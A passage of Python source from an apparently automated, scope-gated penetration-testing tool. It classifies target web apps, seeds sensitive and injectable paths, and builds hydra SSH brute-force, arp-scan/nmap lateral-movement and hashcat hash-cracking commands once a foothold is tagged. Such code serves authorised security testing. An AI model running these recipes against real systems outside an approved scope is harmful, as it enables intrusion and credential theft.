                if tag == "login_candidate" and "wp-login" in note:
                    try:
                        state.findings.remove(item)
                    except ValueError:
                        pass
    except Exception:  # noqa: BLE001 — sync must not crash
        pass
    # WordPress evidence short-circuits lab probes — never invent /bodgeit/ on WP hosts.
    if not cls and _session_has_wordpress_evidence(state):
        cls = "wordpress"
    if not cls and operator_redis_focus(approved):
        cls = "redis"
    # Bare origins often lack fingerprint tokens — cheap GET via exploit_engine
    # so Stage 2 picks the DVWA/GraphQL/REST recipe tree (not generic hydra-only).
    # Clear sticky BLAZAR_APP_CLASS for the probe so a prior DVWA campaign cannot
    # poison a different origin (e.g. :81 GuardianLeaks after :4280 DVWA).
    # Skip live GET when recon already proved HTTP hung / empty / auth-walled,
    # or when WordPress is already evidenced (WPScan path — not lab modules).
    if (
        not cls
        and not web_attack_block_code(state, approved_targets=approved)
        and not _session_has_wordpress_evidence(state)
    ):
        origin = primary_web_origin(approved) or ""
        if origin.startswith(("http://", "https://")):
            prev_hint = os.environ.pop("BLAZAR_APP_CLASS", None)
            try:
                from exploit_engine import infer_attack_app_class

                probed = (infer_attack_app_class(origin) or "").strip().lower()
                # Live Next.js fingerprint must not be overwritten by a false
                # wordpress probe (RSC soft-404 echo of /wp-login.php).
                reject_wp_live = False
                try:
                    from blazar_core.app_class import (
                        live_fingerprint_rejects_wordpress,
                        session_fingerprint_blob,
                    )

                    reject_wp_live = live_fingerprint_rejects_wordpress(
                        session_fingerprint_blob(state), state=state
                    )
                except Exception:  # noqa: BLE001
                    reject_wp_live = False
                if probed == "wordpress" and reject_wp_live:
                    probed = ""
                if probed in {
                    "wordpress",
                    "dvwa",
                    "bwapp",
                    "juice_shop",
                    "sqli_labs",
                    "xvwa",
                    "mutillidae",
                    "bodgeit",
                    "crapi",
                    "webgoat",
                    "graphql",
                    "rest_api",
                    "xss_game",
                    "asp_classic",
                    "asp_net",
                }:
                    cls = probed
            except Exception:  # noqa: BLE001 — sync must not crash Stage 2
                pass
            finally:
                if not cls and prev_hint is not None:
                    os.environ["BLAZAR_APP_CLASS"] = prev_hint
    # Hostname-only SCOPE (no fingerprint yet) — xss-game.appspot.com etc.
    if not cls:
        origin = primary_web_origin(approved) or ""
        host_blob = " ".join(
            [origin]
            + [str(a.get("name", "")) for a in state.assets]
            + [str(t) for t in approved]
        ).lower()
        if "xss-game" in host_blob or "xssgame" in host_blob:
            cls = "xss_game"
    if cls:
        upsert_finding(
            state,
            tag="app_class",
            source="fingerprint",
            note=f"{cls}: inferred from whatweb/nmap evidence",
        )
        upsert_finding(
            state,
            tag=f"app_class_{cls}",
            source="fingerprint",
            note=f"app class {cls}",
        )
        # Drop stale lab app_class_* tags when CMS/class flips (bodgeit→wordpress).
        stale = [
            item
            for item in list(state.findings)
            if str(item.get("tag", "")).lower().startswith("app_class_")
            and str(item.get("tag", "")).lower() != f"app_class_{cls}"
            and str(item.get("tag", "")).lower() != "app_class"
        ]
        for item in stale:
            tag = str(item.get("tag", "")).lower()
            suffix = tag[len("app_class_") :]
            if suffix in _LAB_APP_CLASSES or suffix in {"wordpress", "asp_classic", "asp_net", "graphql", "rest_api", "weblogic", "redis"}:
                try:
                    state.findings.remove(item)
                except ValueError:
                    pass
        # Hint in-process blazar-attack when URL lacks DVWA path tokens (bare :4280/).
        # Never sticky-hint WordPress into lab modules — WPScan is the Stage-2 path.
        if cls in {
            "dvwa",
            "bwapp",
            "juice_shop",
            "sqli_labs",
            "xvwa",
            "mutillidae",
            "bodgeit",
            "crapi",
            "webgoat",
            "graphql",
            "rest_api",
            "xss_game",
            "asp_classic",
            "asp_net",
        }:
            os.environ["BLAZAR_APP_CLASS"] = cls
        else:
            os.environ.pop("BLAZAR_APP_CLASS", None)
    else:
        # Unknown class on this scope — do not leak a prior campaign's hint.
        os.environ.pop("BLAZAR_APP_CLASS", None)
    scheme, authority = assessment_http_authority(approved, state) if approved else ("https", "")
    host = primary_assessment_target(approved) or ""

    def seed_path(path: str, *, loginish: bool = False) -> None:
        bare = _normalize_content_path(path) or path
        if not bare.startswith("/"):
            bare = "/" + bare
        # Never invent /bodgeit/ (or other lab prefixes) on WordPress hosts.
        if cls == "wordpress" and "/bodgeit" in bare.lower():
            return
        merge_content_paths(
            state,
            paths=[bare],
            source="app_class_seed",
            approved_targets=approved,
        )
        if loginish or path_looks_like_login(bare):
            upsert_finding(
                state,
                tag="login_candidate",
                source="app_class_seed",
                note=f"login-like path: {bare}",
            )

    # Prune invented lab seed paths / login candidates when WordPress wins.
    if cls == "wordpress":
        for item in list(state.findings):
            tag = str(item.get("tag", "")).lower()
            note = str(item.get("note", "")).lower()
            source = str(item.get("source", "")).lower()
            if tag == "login_candidate" and "/bodgeit" in note:
                try:
                    state.findings.remove(item)
                except ValueError:
                    pass
                continue
            if tag != "content_paths":
                continue
            if "/bodgeit" not in note and "/webgoat" not in note and "/xvwa" not in note:
                continue
            if source == "app_class_seed" and "/bodgeit" in note:
                try:
                    state.findings.remove(item)
                except ValueError:
                    pass
                continue
            # Structural content_paths note may mix WP + ghost lab seeds.
            parts = [
                part.strip()
                for part in re.split(r"\s*,\s*", note.split(":", 1)[-1] if ":" in note else note)
                if part.strip() and "/bodgeit" not in part.lower()
            ]
            if parts:
                item["note"] = "discovered: " + ", ".join(parts)
            elif source == "app_class_seed":
                try:
                    state.findings.remove(item)
                except ValueError:
                    pass

    for path in _APP_CLASS_SEED_PATHS.get(cls, ()):
        seed_path(path, loginish=("login" in path.lower()))

    # F4: deepen when high-value paths already observed.
    for entry in extract_session_paths(state, approved_host=host):
        bare = entry.get("path") or ""
        low = bare.lower()
        if any(token in low for token in ("/phpinfo", "/config", "/.svn", "phpmyadmin")):
            upsert_finding(
                state,
                tag="info_disclosure",
                source="path_triage",
                note=f"sensitive path exposure candidate: {bare}",
            )
            if "/config" in low:
                seed_path("/config.php")
                seed_path("/config.inc.php")
                seed_path("/.env")
            if "/.svn" in low:
                seed_path("/.svn/entries")
                seed_path("/.svn/wc.db")
            if "phpinfo" in low:
                seed_path("/phpinfo.php")
            if "phpmyadmin" in low:
                seed_path("/phpmyadmin/")
                seed_path("/pma/")
        # A path that contains "graphql" is not a live POST endpoint.
        # Seeding /graphql from that token made whatweb echo the word into
        # the fingerprint and locked sqli/xss/cmdi onto GraphQL no-ops.
        if path_looks_like_login(bare) or path_triage_family(bare) == "login":
            seed_path(bare, loginish=True)
            # Sibling login variants — skip speculative ghosts when a real login
            # path already exists (avoids /admin/login nuclei on /login apps).
            if cls == "dvwa":
                siblings = ("/login.php",)
            else:
                real_logins = {
                    (e.get("path") or "").lower()
                    for e in extract_session_paths(state, approved_host=host)
                    if path_looks_like_login(e.get("path") or "")
                    or path_triage_family(e.get("path") or "") == "login"
                }
                # Only seed siblings when we have no concrete login yet.
                if real_logins & {"/login", "/login.php", "/user/login", "/signin"}:
                    siblings = ()
                else:
                    siblings = ("/login.php", "/login", "/user/login", "/admin/login")
            for sibling in siblings:
                if sibling.lower() != low:
                    seed_path(sibling, loginish=True)
        if re.search(r"(?:[?&](?:url|redirect|next|dest|target|uri)=)", low):
            upsert_finding(
                state,
                tag="ssrf_candidate",
                source="path_triage",
                note=f"SSRF-like parameter on {bare}",
            )
        # Real injection-ish params only — never stamp sqlmap_hypothesis on
        # wp-login.php?redirect_to= / next= / return= login wolves.
        if sqlmap_url_has_injection_param(bare) or (
            re.search(r"[?&]id=", low) and not sqlmap_url_is_redirectish_only(bare)
        ):
            upsert_finding(
                state,
                tag="sqlmap_hypothesis",
                source="path_triage",
                note=f"parameterized URL hypothesis: {join_target_url(scheme, authority or host, bare)}",
            )
        if path_triage_family(bare) == "login" or path_looks_like_login(bare):
            upsert_finding(
                state,
                tag="xss_candidate",
                source="path_triage",
                note=f"reflected-input candidate near login/UI path: {bare}",
            )
        # Form / content surfaces (blog, create, contact) → XSS/SSRF candidates.
        if any(
            token in low
            for token in ("/create", "/blog", "/contact", "/comment", "/search", "/post")
        ):
            upsert_finding(
                state,
                tag="xss_candidate",
                source="path_triage",
                note=f"form/content surface XSS candidate: {bare}",
            )
        if any(
            token in low
            for token in (
                "/create",
                "/contact",
                "/webhook",
                "/proxy",
                "/fetch",
                "/url",
                "/reference",
                "url=",
                "redirect=",
            )
        ):
            upsert_finding(
                state,
                tag="ssrf_candidate",
                source="path_triage",
                note=f"SSRF-like surface candidate: {bare}",
            )

    if cls == "dvwa" and host:
        upsert_finding(
            state,
            tag="sqlmap_hypothesis",
            source="app_class",
            note=(
                "parameterized URL hypothesis: "
                f"{join_target_url(scheme, authority or host, '/vulnerabilities/sqli/')}?id=1"
            ),
        )
        upsert_finding(
            state,
            tag="xss_candidate",
            source="app_class",
            note="XSS candidate surfaces after DVWA login (reflected/stored modules)",
        )
        upsert_finding(
            state,
            tag="login_form",
            source="app_class",
            note="DVWA typically exposes /login.php form auth",
        )
        seed_path("/login.php", loginish=True)
    elif cls == "xss_game" and host:
        upsert_finding(
            state,
            tag="xss_candidate",
            source="app_class",
            note=(
                "XSS Game / multi-level XSS lab — seed all /levelN/frame surfaces "
                "(reflected, DOM post→innerHTML, hash fragment, javascript: next=, "
                "hash gadget)"
            ),
        )
        for level_path in _APP_CLASS_SEED_PATHS.get("xss_game", ()):
            seed_path(level_path)
            upsert_finding(
                state,
                tag="xss_candidate",
                source="app_class_seed",
                note=f"XSS Game level surface: {level_path}",
            )
    elif cls == "graphql" and host:
        gql_url = ""
        origin = primary_web_origin(approved) or join_target_url(
            scheme, authority or host, "/"
        )
        if origin.startswith(("http://", "https://")):
            try:
                from exploit_engine import HttpSession, discover_graphql_endpoint

                discovered = discover_graphql_endpoint(HttpSession(), origin, timeout=4.0)
                if discovered:
                    gql_url = discovered
            except Exception:  # noqa: BLE001 — sync must not crash Stage 2
                gql_url = ""
        # No invented /graphql URL. Path seed ≠ endpoint, and it must not
        # unlock sqlmap --dump (hypothesis said "confirm endpoint" then ignored it).
        if gql_url:
            upsert_finding(
                state,
                tag="graphql_endpoint",
                source="app_class",
                note=f"GraphQL POST endpoint: {gql_url}",
            )
            upsert_finding(
                state,
                tag="sqlmap_hypothesis",
                source="app_class",
                note=(
                    "GraphQL POST injection hypothesis on discovered endpoint "
                    f"{gql_url} (CONFIRM sqlmap; endpoint≠Access)"
                ),
            )
            upsert_finding(
                state,
                tag="xss_candidate",
                source="app_class",
                note="GraphQL/UI XSS candidate after endpoint mapping",
            )
        else:
            upsert_finding(
                state,
                tag="graphql_candidate",
                source="app_class",
                note=(
                    "graphql class without a live POST endpoint "
                    "(path seed ≠ endpoint; no sqlmap; signal≠Access)"
                ),
            )
        seed_path("/graphql")
        parsed_path = ""
        try:
            from urllib.parse import urlparse as _up

            parsed_path = _up(gql_url).path or "/graphql"
        except Exception:
            parsed_path = "/graphql"
        if parsed_path and parsed_path != "/graphql":
            seed_path(parsed_path)
    elif cls == "rest_api" and host:
        upsert_finding(
            state,
            tag="sqlmap_hypothesis",
            source="app_class",
            note=(
                "parameterized URL hypothesis: "
                f"{join_target_url(scheme, authority or host, '/user')}?id=1"
            ),
        )
        upsert_finding(
            state,
            tag="ssrf_candidate",
            source="app_class",
            note="REST SSRF/code-injection candidates via API params (evidence-gated)",
        )
        upsert_finding(
            state,
            tag="xxe_candidate",
            source="app_class",
            note="XML/XXE candidate if API accepts XML Content-Type",
        )
    elif cls == "weblogic" and host:
        upsert_finding(
            state,
            tag="login_candidate",
            source="app_class",
            note="login-like path: /console/login/LoginForm.jsp",
        )
        seed_path("/console/login/LoginForm.jsp", loginish=True)
        seed_path("/management")

    # Track B Task 10: JWT / IDOR candidates from session evidence (never invent).
    # Emit even when web burn is short-circuited so operators still see candidates.
    # N8.1: capped param/form harvest from existing finding notes → *_candidate.
    try:
        from blazar_core.param_harvest import harvest_session_findings

        harvest_session_findings(state, upsert_finding_fn=upsert_finding)
    except Exception:  # noqa: BLE001 — sync must not crash Stage 2
        pass
    _emit_jwt_idor_hypotheses(state)

    # Form / content surfaces when HTML forms were seen but gobuster missed paths.
    # Skip when Stage-2 web burn is already short-circuited (empty / auth wall / hung).
    # WordPress: never invent /create|/upload lab seeds from media-library path noise.
    tags_now = _finding_tags(state)
    if web_attack_block_code(state, approved_targets=approved):
        return cls
    if cls == "wordpress" or _session_has_wordpress_evidence(state):
        return cls
    if tags_now & {"login_form", "login_candidate", "form_detected", "html_form"} or any(
        "form" in str(i.get("note", "")).lower() and str(i.get("tag", "")).lower()
        in {"web_fingerprint", "whatweb", "headers", "http_headers", "tech_stack"}
        for i in state.findings
    ):
        existing = {
            (e.get("path") or "").lower()
            for e in extract_session_paths(state, approved_host=host)
        }
        for guess in ("/create", "/contact", "/comment", "/post", "/blog", "/search", "/upload"):
            if guess not in existing:
                seed_path(guess)
                upsert_finding(
                    state,
                    tag="xss_candidate",
                    source="form_seed",
                    note=f"form/content surface XSS candidate (unconfirmed seed): {guess}",
                )
                if guess in {"/create", "/contact", "/upload"} or "url" in guess:
                    upsert_finding(
                        state,
                        tag="ssrf_candidate",
                        source="form_seed",
                        note=f"SSRF-like surface candidate (unconfirmed seed): {guess}",
                    )
        # Ignore WordPress media-library path strings when deciding upload seeds.
        uploadish = any(
            "upload" in str(i.get("note", "")).lower()
            and "wp-content/uploads" not in str(i.get("note", "")).lower()
            for i in state.findings
        )
        if "/upload" not in existing and (
            uploadish or "upload_candidate" in tags_now
        ):
            seed_path("/upload")
            upsert_finding(
                state,
                tag="upload_candidate",
                source="form_seed",
                note="upload surface candidate (unconfirmed seed): /upload",
            )
    return cls


def build_hydra_ssh(host: str) -> str:
    """CONFIRM-only hydra ssh:// recipe when port 22 was observed open."""
    users, passes = resolve_hydra_wordlists()
    return (
        f"hydra -I -L {users} -P {passes} -t 4 -w {_HYDRA_WAIT_SECS} -f "
        f"ssh://{host}"
    )


def is_private_ipv4(host: str) -> bool:
    """True for RFC1918 / loopback IPv4 (LAN lateral candidates)."""
    text = (host or "").strip().lower().strip("[]")
    if not _IPV4_RE.match(text):
        return False
    try:
        parts = [int(p) for p in text.split(".")]
    except ValueError:
        return False
    if parts[0] == 10:
        return True
    if parts[0] == 127:
        return True
    if parts[0] == 192 and parts[1] == 168:
        return True
    if parts[0] == 172 and 16 <= parts[1] <= 31:
        return True
    return False


def is_rfc1918_ipv4(host: str) -> bool:
    """True for RFC1918 only (excludes loopback — not a lateral LAN)."""
    text = (host or "").strip().lower().strip("[]")
    if not _IPV4_RE.match(text):
        return False
    try:
        parts = [int(p) for p in text.split(".")]
    except ValueError:
        return False
    if parts[0] == 10:
        return True
    if parts[0] == 192 and parts[1] == 168:
        return True
    if parts[0] == 172 and 16 <= parts[1] <= 31:
        return True
    return False


def parse_ipv4_cidr(token: str) -> tuple[str, int] | None:
    """Parse ``a.b.c.d/nn`` → (network_ip, prefix) or None."""
    text = (token or "").strip()
    if "/" not in text:
        return None
    ip_part, _, prefix_s = text.partition("/")
    if not _IPV4_RE.match(ip_part.strip()):
        return None
    try:
        prefix = int(prefix_s)
    except ValueError:
        return None
    if not 0 <= prefix <= 32:
        return None
    return ip_part.strip(), prefix


def ipv4_in_cidr(host: str, network: str, prefix: int) -> bool:
    """True when host IPv4 falls inside network/prefix."""
    if not _IPV4_RE.match(host or "") or not _IPV4_RE.match(network or ""):
        return False
    try:
        host_i = sum(int(p) << (24 - 8 * i) for i, p in enumerate(host.split(".")))
        net_i = sum(int(p) << (24 - 8 * i) for i, p in enumerate(network.split(".")))
    except ValueError:
        return False
    if prefix == 0:
        return True
    mask = (0xFFFFFFFF << (32 - prefix)) & 0xFFFFFFFF
    return (host_i & mask) == (net_i & mask)


def lan_scope_cidrs(approved_targets: Iterable[str]) -> list[str]:
    """Explicit CIDR tokens in SCOPE (e.g. ``192.168.1.0/24``)."""
    out: list[str] = []
    for item in approved_targets:
        text = str(item).strip()
        parsed = parse_ipv4_cidr(text)
        if parsed:
            out.append(f"{parsed[0]}/{parsed[1]}")
            continue
        # Allow "192.168.1.0/24" embedded in raw without scheme.
        m = re.search(r"\b((?:\d{1,3}\.){3}\d{1,3}/\d{1,2})\b", text)
        if m and parse_ipv4_cidr(m.group(1)):
            out.append(m.group(1))
    return list(dict.fromkeys(out))


def lan_scope_hosts(approved_targets: Iterable[str]) -> list[str]:
    """RFC1918 IPv4 hosts explicitly listed in SCOPE (neighbors / foothold LAN)."""
    out: list[str] = []
    for item in approved_targets:
        host = parse_scope_token(str(item)).get("host") or ""
        if is_rfc1918_ipv4(host):
            out.append(host)
    return list(dict.fromkeys(out))


def has_lan_scope(approved_targets: Iterable[str]) -> bool:
    """True when SCOPE includes an RFC1918 IP and/or CIDR (R4 gate; not loopback)."""
    if lan_scope_hosts(approved_targets):
        return True
    for raw in lan_scope_cidrs(approved_targets):
        parsed = parse_ipv4_cidr(raw)
        if not parsed:
            continue
        net, pref = parsed
        # Reject loopback-only CIDRs (127.0.0.0/8).
        if net.startswith("127."):
            continue
        if is_rfc1918_ipv4(net) or pref <= 16:
            return True
        # 172.16/12 and 10/8 / 192.168 covered by is_rfc1918 on network addr when /24 etc.
        if pref >= 8 and (net.startswith("10.") or net.startswith("192.168.") or net.startswith("172.")):
            return True
    return False


def build_arp_scan(approved_targets: Iterable[str] | None = None) -> str:
    """SCOPE-gated local-link discovery. Prefers explicit CIDR over ``--localnet``."""
    approved = list(approved_targets or ())
    cidrs = lan_scope_cidrs(approved)
    if cidrs:
        return f"arp-scan --quiet --ignoredups {cidrs[0]}"
    return "arp-scan --localnet --quiet --ignoredups"


def build_lan_host_nmap(
    host: str,
    *,
    state: SessionState | None = None,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Conservative TCP connect scan of one in-SCOPE LAN neighbor (N15 HV ports)."""
    target = (host or "").strip()
    try:
        from blazar_core.lateral import high_value_ports_csv

        ports = high_value_ports_csv()
    except Exception:  # noqa: BLE001 — fail-open to legacy set
        ports = "80,443,3306,5432,6379,8080,1433,3389"
    t = nmap_timing_flag(state, environ=environ)
    return f"nmap -sT -Pn {t} -p {ports} {target}"


def _parse_arp_scan_hosts(output: str) -> list[dict[str, str]]:
    """Parse ``arp-scan`` rows → ``[{ip, mac, vendor}, …]``."""
    rows: list[dict[str, str]] = []
    for line in (output or "").splitlines():
        text = line.strip()
        if not text or text.lower().startswith(("interface:", "starting", "ending", "packets")):
            continue
        # Typical: 192.168.1.10\taa:bb:cc:dd:ee:ff\tVendor Name
        m = re.match(
            r"^((?:\d{1,3}\.){3}\d{1,3})\s+([0-9a-fA-F:]{11,17})(?:\s+(.*))?$",
            text,
        )
        if not m:
            continue
        rows.append(
            {
                "ip": m.group(1),
                "mac": m.group(2).lower(),
                "vendor": (m.group(3) or "").strip(),
            }
        )
    return rows


def foothold_proven(state: SessionState) -> bool:
    """True when Stage 2 already proved interactive/host access (R4 lateral gate).

    Impact stamps without an access oracle (``unverified_proof`` and no
    ``access_proof``) do not count — stamp_finding must not mint foothold
    from a bare tag note. N15: ``lateral_proven`` / ``foothold_achieved`` count.
    """
    tags = _finding_tags(state)
    if "unverified_proof" in tags and "access_proof" not in tags:
        # Standing/auth from non-stamp paths may still qualify; unverified
        # impact tags alone never gate lateral.
        return bool(
            tags
            & {
                "standing_shell_fired",
                "standing_access_proven",
                "auth_proven",
                "lateral_proven",
                "foothold_achieved",
            }
        )
    return bool(
        tags
        & {
            "cmdi_rce",
            "webshell_rce",
            "rce_proof",
            "standing_shell_fired",
            "standing_access_proven",
            "admin_access_proven",
            "auth_proven",
            "lateral_proven",
            "foothold_achieved",
        }
    )


def lan_neighbor_ips(state: SessionState) -> list[str]:
    """IPs from ``lan_hosts`` findings (discovery output)."""
    ips: list[str] = []
    for item in state.findings:
        if str(item.get("tag", "")).lower() != "lan_hosts":
            continue
        note = str(item.get("note", ""))
        for m in re.finditer(r"\b((?:\d{1,3}\.){3}\d{1,3})\b", note):
            ip = m.group(1)
            if is_rfc1918_ipv4(ip) and ip not in ips:
                ips.append(ip)
    return ips


def in_scope_lan_neighbors(
    state: SessionState,
    approved_targets: Iterable[str],
) -> list[str]:
    """Discovered LAN IPs that are covered by SCOPE (exact host or CIDR)."""
    approved = list(approved_targets or ())
    approved_hosts = {h.lower() for h in lan_scope_hosts(approved)}
    cidrs = []
    for raw in lan_scope_cidrs(approved):
        parsed = parse_ipv4_cidr(raw)
        if parsed:
            cidrs.append(parsed)
    primary = (primary_assessment_target(approved) or "").strip().lower()
    neighbors: list[str] = []
    for ip in lan_neighbor_ips(state):
        low = ip.lower()
        if low == primary:
            continue  # foothold host itself
        if low in approved_hosts:
            neighbors.append(ip)
            continue
        if any(ipv4_in_cidr(ip, net, pref) for net, pref in cidrs):
            neighbors.append(ip)
            continue
    # Also include explicitly scoped private hosts not yet discovered.
    for host in lan_scope_hosts(approved):
        if host.lower() == primary:
            continue
        if host not in neighbors:
            neighbors.append(host)
    return neighbors


def lateral_recipes(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 4,
) -> list[dict[str, str]]:
    """CONFIRM recipes against in-SCOPE LAN neighbors after foothold (R4 + N15)."""
    if not foothold_proven(state) or not has_lan_scope(approved_targets):
        return []
    tags = _finding_tags(state)
    already = {" ".join(c.split()) for c in state.executed_commands}
    recipes: list[dict[str, str]] = []

    def add(tool: str, command: str, note: str, *, vector: str, path: str = "") -> None:
        key = " ".join((command or "").split())
        if not key or key in already:
            return
        if any(item.get("command") == command for item in recipes):
            return
        recipes.append(
            {
                "tool": tool,
                "command": command,
                "gate": "confirm",
                "note": note,
                "path": path,
                "vector": vector,
            }
        )

    # N15: HV port map + tunnel recipes (extends R4; discovery stamps lateral_signal).
    try:
        from blazar_core.lateral import enhanced_lateral_recipes

        for item in enhanced_lateral_recipes(
            tags=tags,
            neighbors=in_scope_lan_neighbors(state, approved_targets),
            cidrs=lan_scope_cidrs(approved_targets),
            already=already,
            limit=max(2, limit),
            timing=nmap_timing_flag(state),
            tool_available=tool_binary_available,
        ):
            add(
                str(item.get("tool", "")),
                str(item.get("command", "")),
                str(item.get("note", "N15 lateral")),
                vector=str(item.get("vector", "lateral")),
                path=str(item.get("path", "")),
            )
    except Exception:  # noqa: BLE001 — fall through to classic R4
        pass

    # N29: chisel/ligolo tunnels + netexec/bloodhound when AD/Windows evidenced.
    try:
        from blazar_core.parrot_tools import parrot_lateral_recipes

        for item in parrot_lateral_recipes(
            tags=tags,
            neighbors=in_scope_lan_neighbors(state, approved_targets),
            host=primary_assessment_target(approved_targets) or "",
            open_ports=observed_open_port_numbers(state),
            fingerprint_blob=_session_fingerprint_blob(state),
            already=already,
            # Emit full N29 tunnel/AD set before classic neighbor pad truncates.
            limit=max(6, limit),
            tool_available=tool_binary_available,
        ):
            add(
                str(item.get("tool", "")),
                str(item.get("command", "")),
                str(item.get("note", "N29 lateral")),
                vector=str(item.get("vector", "lateral")),
                path=str(item.get("path", "")),
            )
    except Exception:  # noqa: BLE001 — fail-open
        pass

    # Discovery first when we have CIDR/LAN scope but no lan_hosts yet.
    if "lan_hosts" not in tags and "lateral_signal" not in tags and tool_binary_available(
        "arp-scan"
    ):
        add(
            "arp-scan",
            build_arp_scan(approved_targets),
            "R4/N15 LAN discovery (SCOPE-gated arp-scan; lateral_signal≠Access)",
            vector="lan_discovery",
        )

    for neighbor in in_scope_lan_neighbors(state, approved_targets)[: max(1, limit)]:
        if tool_binary_available("nmap"):
            add(
                "nmap",
                build_lan_host_nmap(neighbor, state=state),
                f"R4/N15 lateral HV port map of in-SCOPE neighbor {neighbor}",
                vector="lateral_scan",
            )
        if tool_binary_available("hydra") and "hydra_ssh_done" not in tags:
            # Offer SSH hydra only after we know 22 is open on that neighbor, or
            # when open_ports note mentions neighbor:22 — else still allow once
            # as a CONFIRM recipe when operator asked for lateral.
            open_note = (
                _finding_note(state, "open_ports")
                + " "
                + _finding_note(state, f"open_ports_{neighbor}")
            )
            if f"{neighbor}" in open_note and "22/tcp" in open_note.replace(" ", ""):
                add(
                    "hydra",
                    build_hydra_ssh(neighbor),
                    f"R4 lateral SSH hydra on {neighbor} (CONFIRM)",
                    vector="lateral_ssh",
                )
            elif "22" in observed_open_port_numbers(state) and neighbor in lan_scope_hosts(
                approved_targets
            ):
                add(
                    "hydra",
                    build_hydra_ssh(neighbor),
                    f"R4 lateral SSH hydra on scoped neighbor {neighbor} (CONFIRM)",
                    vector="lateral_ssh",
                )
        if len(recipes) >= limit:
            break
    return recipes[:limit]


def is_lateral_intent(text: str) -> bool:
    """Operator asked for LAN lateral / pivot / neighbor attack (R4)."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(
        r"\b(?:use|try|run|do|exploit|fire)\s+lateral\b",
        low,
    ):
        return True
    needles = (
        "lateral",
        "lan scan",
        "arp-scan",
        "arp scan",
        "pivot",
        "same lan",
        "same subnet",
        "neighbor host",
        "other hosts on",
        "scan the lan",
        "lan discovery",
    )
    return any(n in low for n in needles)


def build_iw_iface_probe(*, environ: Mapping[str, str] | None = None) -> str:
    """Read-only iface listing (Stage-1-safe when allowlisted)."""
    _ = environ
    return "iw dev"


# --- Offline hashcat (Stage 2; hydra stays for live auth) ---

_HASHCAT_MODE_PATTERNS: tuple[tuple[int, re.Pattern[str], str], ...] = (
    (1800, re.compile(r"\$6\$[^\s:]{1,64}\$[^\s:]{20,}"), "sha512crypt"),
    (500, re.compile(r"\$1\$[^\s:]{1,64}\$[^\s:]{10,}"), "md5crypt"),
    (3200, re.compile(r"\$2[aby]?\$\d{2}\$[A-Za-z0-9./]{22,}"), "bcrypt"),
    (7400, re.compile(r"\$y\$[^\s$]+\$[^\s$]+\$[^\s:]+"), "yescrypt"),
    (300, re.compile(r"\*[0-9a-fA-F]{40}"), "mysql41"),
    (1000, re.compile(r"(?i)\b[0-9a-f]{32}:[0-9a-f]{32}\b"), "ntlm"),
    (400, re.compile(r"\$[PH]\$[A-Za-z0-9./]{30,}"), "phpass"),
)
_MSF_CMD_TIMEOUT = 300
_HASHCAT_OFFLINE_TIMEOUT = 300


def resolve_hashcat_wordlist(*, environ: Mapping[str, str] | None = None) -> str:
    """Wordlist for offline hashcat; ``HASHCAT_WORDLIST`` → hydra pass list; ≤100k."""
    env = environ if environ is not None else os.environ
    override = str(env.get("HASHCAT_WORDLIST", "")).strip()
    if override and Path(override).is_file():
        return ensure_hydra_wordlist_cap(override)
    _users, passes = resolve_hydra_wordlists(environ=env)
    return passes


def detect_password_hashes(text: str) -> list[dict[str, str]]:
    """Return ``[{mode, label, hash}, …]`` for known hash forms in ``text``."""
    found: list[dict[str, str]] = []
    seen: set[str] = set()
    blob = text or ""
    for mode, pattern, label in _HASHCAT_MODE_PATTERNS:
        for match in pattern.finditer(blob):
            raw = match.group(0).strip()
            if not raw or raw in seen:
                continue
            # Skip obvious false positives (URLs with $).
            if raw.startswith("http") or len(raw) < 8:
                continue
            seen.add(raw)
            found.append({"mode": str(mode), "label": label, "hash": raw})
            if len(found) >= 12:
                return found
    return found


def write_hashcat_hashfile(
    hashes: Sequence[Mapping[str, str]],
    *,
    path: str | None = None,
) -> str:
    """Write unique hash lines to ``/tmp/blazar-hash-*.txt``; return path."""
    lines = []
    for item in hashes:
        h = str(item.get("hash", "")).strip()
        if h and h not in lines:
            lines.append(h)
    if not lines:
        return ""
    out = (path or "").strip() or f"/tmp/blazar-hash-{os.getpid()}.txt"
    try:
        Path(out).write_text("\n".join(lines) + "\n", encoding="utf-8")
    except OSError:
        return ""
    return out


def stamp_hash_candidates_from_text(
    state: SessionState,
    text: str,
    *,
    source: str = "hash-detect",
) -> list[dict[str, str]]:
    """Detect hashes in ``text``, write hashfile, stamp ``hash_candidate`` findings."""
    detected = detect_password_hashes(text)
    if not detected:
        return []
    # Prefer single mode file (first mode wins for MVP recipe).
    primary_mode = detected[0]["mode"]
    same_mode = [d for d in detected if d["mode"] == primary_mode]
    path = write_hashcat_hashfile(same_mode)
    if not path:
        return []
    sample = same_mode[0]["hash"][:48]
    note = (
        f"mode={primary_mode} label={same_mode[0]['label']} "
        f"count={len(same_mode)} sample={sample} path={path}"
    )
    upsert_finding(state, tag="hash_candidate", source=source, note=note)
    return same_mode


def hash_candidate_from_state(state: SessionState) -> dict[str, str] | None:
    """Parse ``hash_candidate`` note → ``{mode, path, label, …}``."""
    note = _finding_note(state, "hash_candidate")
    if not note:
        return None
    mode_m = re.search(r"mode=(\d+)", note)
    path_m = re.search(r"path=(\S+)", note)
    label_m = re.search(r"label=(\S+)", note)
    if not mode_m or not path_m:
        return None
    return {
        "mode": mode_m.group(1),
        "path": path_m.group(1),
        "label": label_m.group(1) if label_m else "",
    }


def build_hashcat_offline(
    mode: str | int,
    hashfile: str,
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM offline ``hashcat -m MODE --quiet HASHFILE WORDLIST`` (≤100k)."""
    path = (hashfile or "").strip()
    if not path:
        return ""
    try:
        m = int(str(mode).strip())
    except ValueError:
        return ""
    if m <= 0:
        return ""
    wl = resolve_hashcat_wordlist(environ=environ)
    return f"hashcat -m {m} --quiet --potfile-disable {shlex.quote(path)} {shlex.quote(wl)}"


def hashcat_offline_recipes(
    state: SessionState,
    *,
    approved_targets: Iterable[str] | None = None,
    limit: int = 2,
    environ: Mapping[str, str] | None = None,
) -> list[dict[str, str]]:
    """CONFIRM recipes when ``hash_candidate`` exists and hashcat is on PATH."""
    _ = approved_targets
    if not tool_binary_available("hashcat"):
        return []
    tags = _finding_tags(state)
    if "hashcat_cracked" in tags or "hashcat_offline_done" in tags:
        return []
    cand = hash_candidate_from_state(state)
    if not cand:
        return []
    path = cand["path"]
    if not Path(path).is_file():
        return []
    cmd = build_hashcat_offline(cand["mode"], path, environ=environ)
    if not cmd:
        return []
    already = {" ".join(c.split()) for c in state.executed_commands}
